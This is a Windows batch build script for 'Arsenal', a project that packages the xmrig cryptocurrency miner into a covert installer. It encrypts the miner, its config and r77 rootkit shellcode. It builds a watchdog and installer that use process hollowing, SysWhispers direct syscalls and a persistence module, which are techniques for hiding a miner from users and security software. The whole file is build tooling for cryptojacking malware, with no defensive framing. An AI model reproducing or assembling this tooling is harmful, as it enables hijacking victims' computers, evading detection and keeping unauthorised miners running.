@echo off
setlocal enabledelayedexpansion

echo ============================================
echo         Arsenal Unified Build
echo ============================================

where cl.exe >nul 2>&1
if %errorlevel% neq 0 (
    echo [ERROR] cl.exe not found. Run from "x64 Native Tools Command Prompt".
    exit /b 1
)

if not exist "bin" mkdir bin
if not exist "resources" mkdir resources
if not exist "resources\encrypted" mkdir resources\encrypted

echo [0] Checking encryption tool...
if not exist "tools\encrypt.exe" (
    echo [*] encrypt.exe not found, compiling...
    if not exist "tools\encrypt.c" (
        echo [ERROR] tools\encrypt.c missing!
        exit /b 1
    )
    cl /nologo /O2 tools\encrypt.c /Fe:tools\encrypt.exe >nul
    if %errorlevel% neq 0 exit /b 1
)

if not exist "resources\xmrig.exe" (
    echo [ERROR] resources\xmrig.exe not found! Place xmrig.exe in resources\ first.
    exit /b 1
)
echo [0.1] Encrypting xmrig.exe...
tools\encrypt.exe resources\xmrig.exe resources\encrypted\xmrig.bin
if %errorlevel% neq 0 exit /b 1

if not exist "resources\config.json" (
    echo [WARNING] resources\config.json not found. Run builder GUI to generate it.
) else (
    echo [0.2] Encrypting config.json...
    tools\encrypt.exe resources\config.json resources\encrypted\config.bin
    if %errorlevel% neq 0 exit /b 1
)

echo [1] Building Watchdog.exe...
cd src\watchdog
rc /nologo /I"..\..\include" resources.rc
if %errorlevel% neq 0 exit /b 1

ml64 /c /Fo SW4Hollow_asm.obj ..\common\hollowing\syswhispers\SW4Hollow.asm
if %errorlevel% neq 0 exit /b 1
cl /nologo /O2 /MT /DNDEBUG /DWIN32_LEAN_AND_MEAN /D_WIN32_WINNT=0x0601 ^
   /I"..\..\include" /I"..\common\hollowing" /I"..\common\hollowing\syswhispers" /I"..\common\utils" ^
   watchdog.cpp ..\common\hollowing\hollowing.cpp ..\common\hollowing\syswhispers\SW4Hollow.c ..\common\utils\utils.cpp SW4Hollow_asm.obj resources.res ^
   /link /SUBSYSTEM:WINDOWS /OUT:watchdog.exe shell32.lib advapi32.lib user32.lib kernel32.lib
if %errorlevel% neq 0 exit /b 1
copy /Y watchdog.exe ..\..\resources\watchdog.exe >nul
cd ..\..

echo [2] Encrypting payloads...
tools\encrypt.exe resources\watchdog.exe       resources\encrypted\watchdog.bin
tools\encrypt.exe resources\Install.shellcode  resources\encrypted\r77_shellcode.bin
if %errorlevel% neq 0 exit /b 1


echo [3] Building stub32.exe...
call "%VSINSTALLDIR%VC\Auxiliary\Build\vcvarsall.bat" x86 >nul
pushd src\stub
rc /nologo /I"..\..\include" stub.rc
if %errorlevel% neq 0 (
    popd
    exit /b 1
)
cl /nologo /O2 /MT /DNDEBUG /DWIN32_LEAN_AND_MEAN /D_WIN32_WINNT=0x0601 ^
   /I"..\..\include" stub.cpp stub.res ^
   /link /SUBSYSTEM:WINDOWS /OUT:stub32.exe kernel32.lib user32.lib
if %errorlevel% neq 0 (
    popd
    exit /b 1
)
copy /Y stub32.exe ..\..\resources\ >nul
popd
call "%VSINSTALLDIR%VC\Auxiliary\Build\vcvarsall.bat" x64 >nul
tools\encrypt.exe resources\stub32.exe resources\encrypted\stub32.bin
if %errorlevel% neq 0 exit /b 1

echo [4] Compiling shared resources...
cd resources
rc /nologo /fo resources.res /I "..\include" resources.rc
if %errorlevel% neq 0 exit /b 1
cd ..

echo [5] Building Installer.exe...
cd src\installer
ml64 /c /Fo SW4Hollow_asm.obj ..\common\hollowing\syswhispers\SW4Hollow.asm
if %errorlevel% neq 0 exit /b 1
cl /nologo /O2 /MT /DNDEBUG /DWIN32_LEAN_AND_MEAN /D_WIN32_WINNT=0x0601 ^
   /I"..\..\include" /I"..\common\hollowing" /I"..\common\hollowing\syswhispers" /I"..\common\persistence" /I"..\common\utils" ^
   main.cpp ..\common\hollowing\hollowing.cpp ..\common\hollowing\syswhispers\SW4Hollow.c ..\common\persistence\persistence.cpp ..\common\utils\utils.cpp SW4Hollow_asm.obj ..\..\resources\resources.res ^
   /link /SUBSYSTEM:WINDOWS /OUT:..\..\bin\Installer.exe shell32.lib advapi32.lib user32.lib kernel32.lib
if %errorlevel% neq 0 exit /b 1
cd ..\..

echo [6] Cleaning intermediate files...
del /Q *.obj src\watchdog\*.obj src\installer\*.obj src\stub\*.obj src\stub\*.res src\watchdog\*.res resources\*.res 2>nul
rmdir /S /Q resources\encrypted 2>nul

echo.
echo [7] Build successful!
echo   - bin\Installer.exe
exit /b 0